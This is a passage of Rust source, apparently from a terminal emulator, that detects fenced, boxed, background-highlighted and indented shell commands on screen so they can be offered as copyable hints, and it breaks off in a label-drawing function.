fn trim_char_range(text: &str, range: Range<usize>) -> Option<(String, Range<usize>)> {
    let chars: Vec<char> = text.chars().collect();
    let end = range.end.min(chars.len());
    let mut s = range.start.min(end);
    let mut e = end;
    while s < e && chars[s].is_whitespace() {
        s += 1;
    }
    while e > s && chars[e - 1].is_whitespace() {
        e -= 1;
    }
    if s >= e {
        return None;
    }
    let slice: String = chars[s..e].iter().collect();
    Some((slice, s..e))
}

fn dedent_lines(raw_lines: &[String]) -> String {
    let min_indent = raw_lines
        .iter()
        .filter(|l| !l.trim().is_empty())
        .map(|l| l.chars().take_while(|&c| c == ' ' || c == '\t').count())
        .min()
        .unwrap_or(0);

    let mut out: Vec<String> = raw_lines
        .iter()
        .map(|l| {
            if l.trim().is_empty() {
                String::new()
            } else {
                l.chars()
                    .skip(min_indent)
                    .collect::<String>()
                    .trim_end()
                    .to_owned()
            }
        })
        .collect();

    while out.first().is_some_and(|l| l.is_empty()) {
        out.remove(0);
    }
    while out.last().is_some_and(|l| l.is_empty()) {
        out.pop();
    }
    out.join("\n")
}

fn parse_fence_marker(trimmed: &str) -> Option<(char, usize)> {
    let first = trimmed.chars().next()?;
    if first != '`' && first != '~' {
        return None;
    }
    let count = trimmed.chars().take_while(|&c| c == first).count();
    (count >= 3).then_some((first, count))
}

fn extract_fenced_code_blocks(
    lines: &[UnwrappedLine],
    excluded_rows: &HashSet<u32>,
    claimed_rows: &mut HashSet<u32>,
    out: &mut Vec<CodeHintCandidate>,
) {
    let mut i = 0usize;
    let mut seen_closed_fence = false;
    while i < lines.len() {
        let Some((open_first_row, open_last_row)) = line_row_bounds(&lines[i]) else {
            i += 1;
            continue;
        };
        if (open_first_row..=open_last_row).any(|r| excluded_rows.contains(&r)) {
            i += 1;
            continue;
        }
        let open_trimmed = lines[i].text().trim();
        let Some((fence_ch, fence_len)) = parse_fence_marker(open_trimmed) else {
            i += 1;
            continue;
        };
        let open_info: String = open_trimmed.chars().skip(fence_len).collect();
        let open_has_info = !open_info.trim().is_empty();

        // Find matching closing fence. Only treat the first bare fence in the viewport (before any
        // block has been closed) as a potentially orphaned closing fence from scrollback above,
        // and only when we hit a recognized code-language opener that itself has a closing fence.
        let mut close_idx = None;
        let mut tagged_opener_idx = None;
        for (j, cand) in lines.iter().enumerate().skip(i + 1) {
            if let Some((r0, r1)) = line_row_bounds(cand)
                && (r0..=r1).any(|r| excluded_rows.contains(&r))
            {
                break;
            }
            let t = cand.text().trim();
            if let Some((ch, len)) = parse_fence_marker(t)
                && ch == fence_ch
                && len >= fence_len
            {
                let info_str: String = t.chars().skip(len).collect();
                let info_trimmed = info_str.trim();
                if info_trimmed.is_empty() {
                    close_idx = Some(j);
                    break;
                } else if !open_has_info
                    && !seen_closed_fence
                    && is_code_lang_tag(info_trimmed)
                    && lines.iter().skip(j + 1).any(|after| {
                        let at = after.text().trim();
                        parse_fence_marker(at).is_some_and(|(ac, al)| {
                            ac == fence_ch
                                && al >= len
                                && at.chars().skip(al).all(char::is_whitespace)
                        })
                    })
                {
                    tagged_opener_idx = Some(j);
                    break;
                }
            }
        }

        if let Some(next_open) = tagged_opener_idx {
            i = next_open;
            continue;
        }
        let Some(end_idx) = close_idx else {
            i += 1;
            continue;
        };
        seen_closed_fence = true;

        let mut body_lines: Vec<String> = Vec::new();
        let mut spans: Vec<RowCellSpan> = Vec::new();
        let mut prev_row: Option<u32> = None;

        for body_line in &lines[i + 1..end_idx] {
            let Some((r0, r1)) = line_row_bounds(body_line) else {
                continue;
            };
            if let Some(pr) = prev_row
                && r0 > pr + 1
            {
                for _ in 0..(r0 - pr - 1) {
                    body_lines.push(String::new());
                }
            }
            prev_row = Some(r1);
            body_lines.push(body_line.text().to_owned());

            let total_chars = body_line.char_cells().len();
            if let Some((_, trimmed_range)) = trim_char_range(body_line.text(), 0..total_chars) {
                spans.extend(body_line.cell_spans_for_char_range(trimmed_range));
            }
        }

        let dedented = dedent_lines(&body_lines);
        let text = if fence_info_allows_dollar_prompt_strip(&open_info) {
            strip_block_dollar_prompts(dedented)
        } else {
            dedented
        };
        if text.chars().count() >= MIN_CODE_HINT_CHARS && !spans.is_empty() {
            for r in open_first_row
                ..=line_row_bounds(&lines[end_idx]).map_or(open_last_row, |(_, r1)| r1)
            {
                claimed_rows.insert(r);
            }
            out.push(CodeHintCandidate { text, spans });
        }

        i = end_idx + 1;
    }
}

fn is_box_top(trimmed: &str) -> Option<bool> {
    let mut chars = trimmed.chars();
    let first = chars.next()?;
    let last = chars.next_back()?;
    let matched = matches!((first, last), ('╭', '╮') | ('┌', '┐') | ('┏', '┓'));
    if !matched {
        return None;
    }
    let middle: String = trimmed
        .chars()
        .skip(1)
        .take(trimmed.chars().count().saturating_sub(2))
        .collect();
    if !middle.contains('─') && !middle.contains('━') {
        return None;
    }
    let label_tokens: Vec<&str> = middle
        .split(|c: char| matches!(c, '─' | '━') || c.is_whitespace())
        .filter(|s| !s.is_empty())
        .collect();
    let has_lang_tag = label_tokens.len() == 1 && is_code_lang_tag(label_tokens[0]);
    Some(has_lang_tag)
}

fn is_box_bottom(trimmed: &str) -> bool {
    let mut chars = trimmed.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    let Some(last) = chars.next_back() else {
        return false;
    };
    matches!((first, last), ('╰', '╯') | ('└', '┘') | ('┗', '┛'))
        && trimmed.chars().any(|c| matches!(c, '─' | '━'))
}

fn extract_box_inner(line: &UnwrappedLine) -> Option<(String, Range<usize>)> {
    let chars: Vec<char> = line.text().chars().collect();
    let mut left = 0usize;
    while left < chars.len() && chars[left].is_whitespace() {
        left += 1;
    }
    if left >= chars.len() || !matches!(chars[left], '│' | '┃') {
        return None;
    }
    let mut right = chars.len();
    while right > left + 1 && chars[right - 1].is_whitespace() {
        right -= 1;
    }
    if right <= left + 1 || !matches!(chars[right - 1], '│' | '┃') {
        return None;
    }
    let inner_start = left + 1;
    let inner_end = right - 1;
    let raw: String = chars[inner_start..inner_end].iter().collect();
    Some((raw, inner_start..inner_end))
}

fn extract_boxed_code_blocks(
    lines: &[UnwrappedLine],
    excluded_rows: &HashSet<u32>,
    claimed_rows: &mut HashSet<u32>,
    out: &mut Vec<CodeHintCandidate>,
) {
    let mut i = 0usize;
    while i < lines.len() {
        let Some((top_r0, top_r1)) = line_row_bounds(&lines[i]) else {
            i += 1;
            continue;
        };
        if (top_r0..=top_r1).any(|r| excluded_rows.contains(&r) || claimed_rows.contains(&r)) {
            i += 1;
            continue;
        }
        let Some(has_lang_tag) = is_box_top(lines[i].text().trim()) else {
            i += 1;
            continue;
        };

        let mut j = i + 1;
        let mut inner_rows: Vec<(usize, String, Range<usize>)> = Vec::new();
        let mut closed = false;

        while j < lines.len() {
            let Some((r0, r1)) = line_row_bounds(&lines[j]) else {
                break;
            };
            if (r0..=r1).any(|r| excluded_rows.contains(&r) || claimed_rows.contains(&r)) {
                break;
            }
            if is_box_bottom(lines[j].text().trim()) {
                closed = true;
                break;
            }
            let Some((raw_inner, inner_range)) = extract_box_inner(&lines[j]) else {
                break;
            };
            inner_rows.push((j, raw_inner, inner_range));
            j += 1;
        }

        if !closed || inner_rows.is_empty() {
            i += 1;
            continue;
        }

        // Skip an optional leading language tag line inside the box.
        let mut start_inner = 0usize;
        if inner_rows.len() >= 2 && is_code_lang_tag(inner_rows[0].1.trim()) {
            start_inner = 1;
        }
        let body_slice = &inner_rows[start_inner..];
        let body_texts: Vec<String> = body_slice.iter().map(|(_, s, _)| s.clone()).collect();
        let text = strip_block_dollar_prompts(dedent_lines(&body_texts));

        let looks_code = has_lang_tag
            || start_inner > 0
            || (!cjk_ratio_exceeds_half(&text)
                && (text.lines().any(|l| looks_like_shell_command(l.trim()))
                    || has_code_syntax_signals(&text)));

        if looks_code && text.chars().count() >= MIN_CODE_HINT_CHARS {
            let mut spans: Vec<RowCellSpan> = Vec::new();
            for (line_idx, _, inner_range) in body_slice {
                if let Some((_, trimmed_range)) =
                    trim_char_range(lines[*line_idx].text(), inner_range.clone())
                {
                    spans.extend(lines[*line_idx].cell_spans_for_char_range(trimmed_range));
                }
            }
            if !spans.is_empty() {
                let bot_r1 = line_row_bounds(&lines[j]).map_or(top_r1, |(_, r1)| r1);
                for r in top_r0..=bot_r1 {
                    claimed_rows.insert(r);
                }
                out.push(CodeHintCandidate { text, spans });
            }
            i = j + 1;
        } else {
            i += 1;
        }
    }
}

struct BgRun {
    line_idx: usize,
    bg: Option<Rgb>,
    char_range: Range<usize>,
    first_row: u32,
    last_row: u32,
    bg_start_col: u16,
    bg_span_width: u16,
    covers_full_line_text: bool,
}

fn extract_bg_code_candidates(
    lines: &[UnwrappedLine],
    bg_snapshot: &ViewportBgSnapshot,
    bg_by_row: &HashMap<u32, Vec<ViewportBgSpan>>,
    excluded_rows: &HashSet<u32>,
    claimed_rows: &mut HashSet<u32>,
    out: &mut Vec<CodeHintCandidate>,
) {
    if bg_snapshot.spans.is_empty() {
        return;
    }

    let mut block_runs: Vec<BgRun> = Vec::new();
    let mut inline_runs: Vec<BgRun> = Vec::new();

    for (line_idx, line) in lines.iter().enumerate() {
        let Some((r0, r1)) = line_row_bounds(line) else {
            continue;
        };
        if (r0..=r1).any(|r| excluded_rows.contains(&r) || claimed_rows.contains(&r)) {
            continue;
        }

        let cells = line.char_cells();
        let chars: Vec<char> = line.text().chars().collect();
        if cells.len() != chars.len() || chars.is_empty() {
            continue;
        }

        // Determine non-whitespace bounds on this logical line.
        let non_ws_start = chars.iter().position(|c| !c.is_whitespace());
        let non_ws_end = chars
            .iter()
            .rposition(|c| !c.is_whitespace())
            .map(|p| p + 1);
        let (Some(nw_start), Some(nw_end)) = (non_ws_start, non_ws_end) else {
            continue;
        };

        // Group contiguous character ranges sharing the same non-dominant background color.
        let mut active: Option<(usize, Option<Rgb>)> = None;
        let mut line_runs: Vec<(Range<usize>, Option<Rgb>)> = Vec::new();
        for (idx, cell) in cells.iter().enumerate() {
            let cell_bg = bg_at_cell(bg_by_row, cell.row, cell.col);
            match (active, cell_bg) {
                (Some((start, prev_bg)), Some(curr_bg)) if prev_bg == curr_bg => {
                    active = Some((start, prev_bg));
                }
                (Some((start, prev_bg)), Some(curr_bg)) => {
                    line_runs.push((start..idx, prev_bg));
                    active = Some((idx, curr_bg));
                }
                (Some((start, prev_bg)), None) => {
                    line_runs.push((start..idx, prev_bg));
                    active = None;
                }
                (None, Some(curr_bg)) => {
                    active = Some((idx, curr_bg));
                }
                (None, None) => {}
            }
        }
        if let Some((start, prev_bg)) = active {
            line_runs.push((start..chars.len(), prev_bg));
        }

        for (char_range, bg) in line_runs {
            let Some((_, trimmed_range)) = trim_char_range(line.text(), char_range.clone()) else {
                continue;
            };
            let first_cell = cells[trimmed_range.start];
            let last_cell = cells[trimmed_range.end - 1];
            let (bg_start_col, bg_span_width) = bg_by_row
                .get(&first_cell.row)
                .and_then(|row_spans| {
                    row_spans.iter().find(|s| {
                        s.bg == bg
                            && first_cell.col >= s.span.start_col
                            && first_cell.col < s.span.end_col
                    })
                })
                .map_or((first_cell.col, 0), |s| {
                    (
                        s.span.start_col,
                        s.span.end_col.saturating_sub(s.span.start_col),
                    )
                });

            let covers_full_line_text = char_range.start <= nw_start && char_range.end >= nw_end;

            let run = BgRun {
                line_idx,
                bg,
                char_range: trimmed_range,
                first_row: first_cell.row,
                last_row: last_cell.row,
                bg_start_col,
                bg_span_width,
                covers_full_line_text,
            };

            if run.covers_full_line_text {
                block_runs.push(run);
            } else {
                inline_runs.push(run);
            }
        }
    }

    // Group contiguous full-line background runs with matching bg & alignment into code blocks.
    let mut b = 0usize;
    while b < block_runs.len() {
        let mut end = b;
        while end + 1 < block_runs.len() {
            let prev = &block_runs[end];
            let next = &block_runs[end + 1];
            let rows_ordered = next.first_row > prev.last_row;
            let intervening_excluded =
                ((prev.last_row + 1)..next.first_row).any(|r| excluded_rows.contains(&r));
            let intervening_other_line = next.line_idx != prev.line_idx + 1;
            let same_bg = next.bg == prev.bg;
            let wide_threshold = (u32::from(bg_snapshot.cols) * 3) / 4;
            let aligned = next.bg_start_col.abs_diff(prev.bg_start_col) <= 2
                || (u32::from(next.bg_span_width) >= wide_threshold
                    && u32::from(prev.bg_span_width) >= wide_threshold);
            let gap_is_same_bg = rows_ordered
                && ((prev.last_row + 1)..next.first_row).all(|r| {
                    bg_by_row.get(&r).is_some_and(|row_spans| {
                        row_spans.iter().any(|s| {
                            s.bg == prev.bg
                                && (s.span.start_col.abs_diff(prev.bg_start_col) <= 2
                                    || u32::from(s.span.end_col.saturating_sub(s.span.start_col))
                                        >= wide_threshold)
                        })
                    })
                });
            if gap_is_same_bg
                && !intervening_excluded
                && !intervening_other_line
                && same_bg
                && aligned
            {
                end += 1;
            } else {
                break;
            }
        }

        let group = &block_runs[b..=end];
        let mut start_in_group = 0usize;
        if group.len() >= 2 && group[1].first_row > group[0].last_row + 1 {
            let first_text: String = lines[group[0].line_idx]
                .text()
                .chars()
                .skip(group[0].char_range.start)
                .take(group[0].char_range.len())
                .collect();
            let lower = first_text.trim().to_ascii_lowercase();
            if is_code_lang_tag(&lower) && !KNOWN_CLI_COMMANDS.contains(&lower.as_str()) {
                start_in_group = 1;
            }
        }
        let body = &group[start_in_group..];

        let mut raw_lines: Vec<String> = Vec::new();
        let mut spans: Vec<RowCellSpan> = Vec::new();
        let mut prev_row: Option<u32> = None;

        for run in body {
            if let Some(pr) = prev_row
                && run.first_row > pr + 1
            {
                for _ in 0..(run.first_row - pr - 1) {
                    raw_lines.push(String::new());
                }
            }
            prev_row = Some(run.last_row);
            // Preserve relative indentation within the block by slicing from line start up to end.
            let line = &lines[run.line_idx];
            let slice: String = line.text().chars().take(run.char_range.end).collect();
            raw_lines.push(slice);
            spans.extend(line.cell_spans_for_char_range(run.char_range.clone()));
        }

        let text = strip_block_dollar_prompts(dedent_lines(&raw_lines));
        let is_wide_banner = body
            .iter()
            .all(|r| u32::from(r.bg_span_width) * 4 >= u32::from(bg_snapshot.cols) * 3);

        let reject_wide_prose = is_wide_banner
            && (text.starts_with(['❯', '›'])
                || (cjk_ratio_exceeds_half(&text) && !has_code_syntax_signals(&text)));

        let valid_single_or_block = if body.len() == 1 {
            looks_like_inline_code_text(&text) || looks_like_shell_command(&text)
        } else {
            text.chars().count() >= MIN_CODE_HINT_CHARS
                && text.chars().filter(|c| c.is_ascii_alphanumeric()).count() >= 2
        };

        if !reject_wide_prose && valid_single_or_block && !spans.is_empty() {
            for run in group {
                for r in run.first_row..=run.last_row {
                    claimed_rows.insert(r);
                }
            }
            out.push(CodeHintCandidate { text, spans });
        }

        b = end + 1;
    }

    // Emit inline code spans (non-full-line background pills such as `opencode auth login`).
    for run in inline_runs {
        if (run.first_row..=run.last_row).any(|r| claimed_rows.contains(&r)) {
            continue;
        }
        let line = &lines[run.line_idx];
        let raw_text: String = line
            .text()
            .chars()
            .skip(run.char_range.start)
            .take(run.char_range.len())
            .collect();
        let trimmed = raw_text.trim();
        if !looks_like_inline_code_text(trimmed) {
            continue;
        }
        let spans = line.cell_spans_for_char_range(run.char_range);
        if spans.is_empty() {
            continue;
        }
        out.push(CodeHintCandidate {
            text: trimmed.to_owned(),
            spans,
        });
    }
}

fn strip_code_gutter(line: &UnwrappedLine) -> Option<(usize, u16, Range<usize>, String)> {
    let chars: Vec<char> = line.text().chars().collect();
    let cells = line.char_cells();
    if chars.len() != cells.len() || chars.is_empty() {
        return None;
    }

    let first_non_ws = chars.iter().position(|c| !c.is_whitespace())?;
    let mut start_idx = first_non_ws;
    let first_col = cells[first_non_ws].col;

    // Accept either `│ <cmd>` / `▎ <cmd>` code gutters or 2..=10 columns of indentation.
    let has_gutter = matches!(chars[first_non_ws], '│' | '▎' | '┃')
        && first_non_ws + 1 < chars.len()
        && chars[first_non_ws + 1].is_whitespace();
    if has_gutter {
        start_idx = first_non_ws + 1;
        while start_idx < chars.len() && chars[start_idx].is_whitespace() {
            start_idx += 1;
        }
    } else if !(2..=10).contains(&first_col) {
        return None;
    }

    let mut end_idx = chars.len();
    while end_idx > start_idx && chars[end_idx - 1].is_whitespace() {
        end_idx -= 1;
    }
    if start_idx >= end_idx {
        return None;
    }

    if has_gutter && matches!(chars[end_idx - 1], '│' | '┃') {
        return None;
    }
    let indent_col = cells[start_idx].col;
    let text: String = chars[start_idx..end_idx].iter().collect();
    Some((start_idx, indent_col, start_idx..end_idx, text))
}

fn strip_quoted_segments(text: &str) -> String {
    let mut out = String::with_capacity(text.len());
    let mut quote: Option<char> = None;
    let mut escaped = false;
    for ch in text.chars() {
        if escaped {
            escaped = false;
            continue;
        }
        if let Some(q) = quote {
            if ch == '\\' && q == '"' {
                escaped = true;
            } else if ch == q {
                quote = None;
            }
        } else if ch == '\'' || ch == '"' {
            quote = Some(ch);
            out.push(' ');
        } else {
            out.push(ch);
        }
    }
    out
}

/// Conservative classifier for standalone shell commands rendered without background fills or
/// fences (e.g. `opencode auth login google-ai-plan`, `brew update && brew upgrade ...`).
pub(super) fn looks_like_shell_command(raw: &str) -> bool {
    let trimmed = raw.trim();
    if trimmed.len() < 4 || trimmed.len() > 320 {
        return false;
    }
    if trimmed.starts_with([
        '●', '○', '⠙', '⠹', '⠸', '⠼', '⠴', '⠦', '⠧', '⠇', '⠏', '∴', '❯', '›', '└', '├', '╰', '╭',
        '┌', '─', '━', '•', '▶', '▼', '✔', '✗', '⚠', '🟢', '🟡', '🔴', '⚪', '-', '*',
    ]) {
        return false;
    }

    // Reject Japanese / CJK punctuation or unquoted CJK prose.
    let unquoted = strip_quoted_segments(trimmed);
    if unquoted.chars().any(|c| {
        is_cjk_char(c) || matches!(c, '。' | '、' | '！' | '？' | '（' | '）' | '「' | '」')
    }) {
        return false;
    }

    let has_dollar_prompt = strip_leading_dollar_prompt(trimmed).is_some();
    let body = strip_leading_dollar_prompt(trimmed).unwrap_or(trimmed);
    let tokens: Vec<&str> = body.split_whitespace().collect();
    if tokens.len() < 2 {
        return false;
    }

    // Reject English sentences ending in prose punctuation (allow paths like `./foo` or `v2.5.1`).
    if let Some(last_tok) = tokens.last()
        && let Some(last_ch) = last_tok.chars().last()
    {
        if matches!(last_ch, '?' | '!' | ',') {
            return false;
        }
        if last_ch == '.' {
            let prefix = &last_tok[..last_tok.len() - 1];
            if !prefix.is_empty() && prefix.chars().all(|c| c.is_ascii_alphabetic()) {
                return false;
            }
        }
    }

    // Skip leading `KEY=VALUE` env assignments and `sudo` / `rtk` wrappers to find the command word.
    let mut cmd_idx = 0usize;
    let mut has_env_assign = false;
    while cmd_idx < tokens.len() {
        let tok = tokens[cmd_idx];
        if let Some((k, _)) = tok.split_once('=')
            && !k.is_empty()
            && k.chars()
                .all(|c| c.is_ascii_uppercase() || c.is_ascii_digit() || c == '_')
        {
            has_env_assign = true;
            cmd_idx += 1;
            continue;
        }
        if matches!(tok, "sudo" | "rtk" | "env" | "nohup" | "exec" | "time")
            && cmd_idx + 1 < tokens.len()
        {
            cmd_idx += 1;
            continue;
        }
        break;
    }
    if cmd_idx >= tokens.len() {
        return false;
    }

    let cmd = tokens[cmd_idx];
    let cmd_first = cmd.chars().next().unwrap_or_default();
    if !(cmd_first.is_ascii_lowercase() || matches!(cmd_first, '.' | '/' | '~')) {
        return false;
    }
    if !cmd
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | '/' | '~'))
    {
        return false;
    }
    if cmd.ends_with(['.', ':', ',']) {
        return false;
    }

    let cmd_basename = cmd.rsplit('/').next().unwrap_or(cmd);
    let known_cmd = KNOWN_CLI_COMMANDS.contains(&cmd_basename);

    let rest = &tokens[cmd_idx + 1..];
    let has_flag = rest.iter().any(|t| {
        (t.starts_with("--") && t.len() >= 3)
            || (t.starts_with('-')
                && t.len() >= 2
                && t.chars().nth(1).is_some_and(|c| c.is_ascii_alphabetic()))
    });
    let has_shell_op = tokens
        .iter()
        .any(|&t| matches!(t, "&&" | "||" | "|" | ">" | ">>" | "2>&1" | ";"))
        || body.contains("$(");
    let has_path_or_pkg = rest.iter().any(|t| {
        t.contains('/')
            || t.starts_with("~/")
            || t.starts_with("./")
            || t.contains('@')
            || (t.contains('=') && !t.starts_with('='))
    });
    let has_kebab_arg = rest.iter().any(|t| {
        t.contains('-')
            && !t.starts_with('-')
            && !t.ends_with('-')
            && t.chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '-' | '_' | '.' | ':' | '/'))
    });

    let prose_stopword_count = tokens
        .iter()
        .filter(|t| {
            let lower = t.to_ascii_lowercase();
            ENGLISH_PROSE_STOPWORDS.contains(&lower.as_str())
        })
        .count();

    let has_explicit_signal = has_dollar_prompt
        || has_env_assign
        || has_flag
        || has_shell_op
        || has_path_or_pkg
        || has_kebab_arg;

    // Reject prose phrases like `open the settings` or `find a file`.
    if prose_stopword_count >= 2 && !has_shell_op && !has_flag {
        return false;
    }
    if prose_stopword_count >= 1
        && !has_explicit_signal
        && rest.first().is_some_and(|t| {
            let lower = t.to_ascii_lowercase();
            matches!(
                lower.as_str(),
                "a" | "an" | "the" | "to" | "your" | "our" | "this" | "that"
            )
        })
    {
        return false;
    }

    let is_build_tool_target = matches!(cmd_basename, "make" | "just")
        && rest.len() == 1
        && is_common_build_target(rest[0]);
    let strong_known_cmd = known_cmd && !AMBIGUOUS_ENGLISH_COMMANDS.contains(&cmd_basename);
    strong_known_cmd || has_explicit_signal || is_build_tool_target
}

fn is_common_build_target(arg: &str) -> bool {
    let lower = arg.to_ascii_lowercase();
    if matches!(
        lower.as_str(),
        "all"
            | "build"
            | "check"
            | "clean"
            | "debug"
            | "dev"
            | "dist"
            | "docs"
            | "down"
            | "fmt"
            | "format"
            | "help"
            | "init"
            | "install"
            | "lint"
            | "release"
            | "run"
            | "setup"
            | "start"
            | "stop"
            | "test"
            | "tests"
            | "uninstall"
            | "up"
            | "watch"
    ) {
        return true;
    }
    !ENGLISH_PROSE_STOPWORDS.contains(&lower.as_str())
        && arg.chars().any(|c| matches!(c, '_' | '-' | ':' | '/'))
        && arg
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.' | ':' | '/'))
}

/// Returns `true` if `line` contains an unquoted shell heredoc operator (`<<` or `<<-`,
/// excluding `<<<` here-strings). Plain unframed indented command extraction suppresses commands
/// opening a heredoc because body/terminator boundaries are ambiguous without a fence/box/bg;
/// fenced, boxed, and background-styled code blocks still extract complete heredocs verbatim.
fn contains_unquoted_heredoc(line: &str) -> bool {
    let bytes = line.as_bytes();
    let mut pos = 0usize;
    let mut quote: Option<u8> = None;

    while pos < bytes.len() {
        let b = bytes[pos];
        if let Some(q) = quote {
            if b == b'\\' && q == b'"' && pos + 1 < bytes.len() {
                pos += 2;
                continue;
            }
            if b == q {
                quote = None;
            }
            pos += 1;
            continue;
        }
        if b == b'\\' && pos + 1 < bytes.len() {
            pos += 2;
            continue;
        }
        if b == b'\'' || b == b'"' {
            quote = Some(b);
            pos += 1;
            continue;
        }
        if b == b'<' && pos + 1 < bytes.len() && bytes[pos + 1] == b'<' {
            if pos + 2 < bytes.len() && bytes[pos + 2] == b'<' {
                pos += 3;
                continue;
            }
            return true;
        }
        pos += 1;
    }
    false
}

/// Returns `true` if a plain unframed command block has unbalanced quotes, brackets, shell
/// compound keywords (`if`/`fi`, `case`/`esac`, `for`/`while`/`until`/`do`/`done`), or ends with a
/// dangling continuation operator (`\`, `&&`, `||`, `|`).
fn has_incomplete_shell_construct(lines: &[&str]) -> bool {
    let mut quote: Option<char> = None;
    let mut paren_depth: i32 = 0;
    let mut brace_depth: i32 = 0;
    let mut bracket_depth: i32 = 0;
    let mut if_depth: i32 = 0;
    let mut case_depth: i32 = 0;
    let mut loop_depth: i32 = 0;
    let mut do_depth: i32 = 0;
    let mut saw_then = false;
    let mut saw_fi = false;

    for &raw_line in lines {
        let line = strip_leading_dollar_prompt(raw_line.trim()).unwrap_or(raw_line.trim());
        let mut unquoted = String::with_capacity(line.len());
        let mut chars = line.chars().peekable();
        while let Some(ch) = chars.next() {
            if let Some(q) = quote {
                if ch == '\\' && q == '"' {
                    let _ = chars.next();
                    continue;
                }
                if ch == q {
                    quote = None;
                }
                continue;
            }
            if ch == '\\' {
                let _ = chars.next();
                continue;
            }
            if ch == '\'' || ch == '"' {
                quote = Some(ch);
                unquoted.push(' ');
                continue;
            }
            match ch {
                '(' => paren_depth += 1,
                ')' => paren_depth -= 1,
                '{' => brace_depth += 1,
                '}' => brace_depth -= 1,
                '[' => bracket_depth += 1,
                ']' => bracket_depth -= 1,
                _ => {}
            }
            unquoted.push(ch);
        }

        // Only inspect reserved words in command position (start of a line or after `;`, `|`,
        // `&`, `(`, `{`, `then`, `do`, `else`, `elif`) so arguments like `echo done` are never
        // mistaken for loop terminators.
        for clause in unquoted.split([';', '|', '&', '(', ')', '{', '}']) {
            for word in clause.split_whitespace() {
                match word {
                    "if" => if_depth += 1,
                    "then" => {
                        saw_then = true;
                        continue;
                    }
                    "elif" | "else" => continue,
                    "fi" => {
                        saw_fi = true;
                        if_depth -= 1;
                    }
                    "case" => case_depth += 1,
                    "esac" => case_depth -= 1,
                    "for" | "while" | "until" | "select" => loop_depth += 1,
                    "do" => {
                        do_depth += 1;
                        continue;
                    }
                    "done" => {
                        do_depth -= 1;
                        if loop_depth > 0 {
                            loop_depth -= 1;
                        }
                    }
                    _ => {}
                }
                break;
            }
        }
    }

    if quote.is_some()
        || paren_depth != 0
        || brace_depth != 0
        || bracket_depth != 0
        || if_depth != 0
        || case_depth != 0
        || loop_depth != 0
        || do_depth != 0
        || (saw_then && !saw_fi)
    {
        return true;
    }

    if let Some(last) = lines.last().map(|l| l.trim_end())
        && (ends_with_unescaped_backslash(last)
            || last.ends_with("&&")
            || last.ends_with("||")
            || last.ends_with('|'))
    {
        return true;
    }

    false
}

struct IndentedCmdLine {
    line_idx: usize,
    indent_col: u16,
    char_range: Range<usize>,
    text: String,
    first_row: u32,
    last_row: u32,
}

fn extract_indented_command_blocks(
    lines: &[UnwrappedLine],
    excluded_rows: &HashSet<u32>,
    claimed_rows: &mut HashSet<u32>,
    out: &mut Vec<CodeHintCandidate>,
) {
    let mut i = 0usize;
    while i < lines.len() {
        let Some((r0, r1)) = line_row_bounds(&lines[i]) else {
            i += 1;
            continue;
        };
        if (r0..=r1).any(|r| excluded_rows.contains(&r) || claimed_rows.contains(&r)) {
            i += 1;
            continue;
        }
        let Some((_, indent_col, char_range, text)) = strip_code_gutter(&lines[i]) else {
            i += 1;
            continue;
        };
        if !looks_like_shell_command(&text) {
            i += 1;
            continue;
        }

        // Group adjacent indented command lines (including backslash line continuations).
        let mut has_heredoc = contains_unquoted_heredoc(&text);
        let mut group: Vec<IndentedCmdLine> = vec![IndentedCmdLine {
            line_idx: i,
            indent_col,
            char_range,
            text,
            first_row: r0,
            last_row: r1,
        }];
        let mut j = i + 1;
        while j < lines.len() {
            let Some((nr0, nr1)) = line_row_bounds(&lines[j]) else {
                break;
            };
            let prev_last_row = group.last().map_or(r1, |g| g.last_row);
            if nr0 != prev_last_row + 1 {
                break;
            }
            if (nr0..=nr1).any(|r| excluded_rows.contains(&r) || claimed_rows.contains(&r)) {
                break;
            }
            let Some((_, next_indent, next_range, next_text)) = strip_code_gutter(&lines[j]) else {
                break;
            };
            let prev_continues = group
                .last()
                .is_some_and(|g| ends_with_unescaped_backslash(&g.text));
            if prev_continues
                || (next_indent.abs_diff(indent_col) <= 2 && looks_like_shell_command(&next_text))
            {
                if contains_unquoted_heredoc(&next_text) {
                    has_heredoc = true;
                }
                group.push(IndentedCmdLine {
                    line_idx: j,
                    indent_col: next_indent,
                    char_range: next_range,
                    text: next_text,
                    first_row: nr0,
                    last_row: nr1,
                });
                j += 1;
            } else {
                break;
            }
        }

        let group_texts: Vec<&str> = group.iter().map(|g| g.text.as_str()).collect();
        // Fail closed for unframed heredocs or incomplete compound/quoted/continued shell commands
        // so partial snippets cannot leave the shell waiting for input when pasted.
        if has_heredoc || has_incomplete_shell_construct(&group_texts) {
            for item in &group {
                for r in item.first_row..=item.last_row {
                    claimed_rows.insert(r);
                }
            }
            i = j;
            continue;
        }

        let base_indent = group
            .iter()
            .map(|g| g.indent_col)
            .min()
            .unwrap_or(indent_col);
        let mut spans: Vec<RowCellSpan> = Vec::new();
        let mut joined_lines: Vec<String> = Vec::new();
        let mut prev_continued = false;

        for mut item in group {
            if prev_continued {
                let extra_spaces = usize::from(item.indent_col.saturating_sub(base_indent));
                if extra_spaces > 0 {
                    item.text = format!("{}{}", " ".repeat(extra_spaces), item.text);
                }
            } else if let Some(stripped) = strip_leading_dollar_prompt(&item.text) {
                let prefix_chars = item.text.chars().count() - stripped.chars().count();
                item.char_range.start =
                    (item.char_range.start + prefix_chars).min(item.char_range.end);
                item.text = stripped.to_owned();
            }
            prev_continued = ends_with_unescaped_backslash(&item.text);
            spans.extend(lines[item.line_idx].cell_spans_for_char_range(item.char_range));
            joined_lines.push(item.text);
            for r in item.first_row..=item.last_row {
                claimed_rows.insert(r);
            }
        }

        if !spans.is_empty() {
            out.push(CodeHintCandidate {
                text: joined_lines.join("\n"),
                spans,
            });
        }
        i = j;
    }
}

/// Draws each hint's label over the first cell of its target, and underlines the target.
/// Hints that no longer match the typed prefix are hidden.
#[allow(clippy::too_many_arguments)]
pub(super) fn emit_link_hint_labels(
    state: &LinkHintState,
    content_rect: RectF,
    clip_rect: Rect,
    metrics: CellMetrics,
    scroll_y: f32,
    label_bg: Color,
    label_fg: Color,
    typed_fg: Color,
    draw_list: &mut DrawList,
) {
    let cell_w = metrics.cell_width.max(1.0);
    let cell_h = metrics.cell_height.max(1.0);
    let typed_len = state.typed.len();

    for hint in &state.hints {
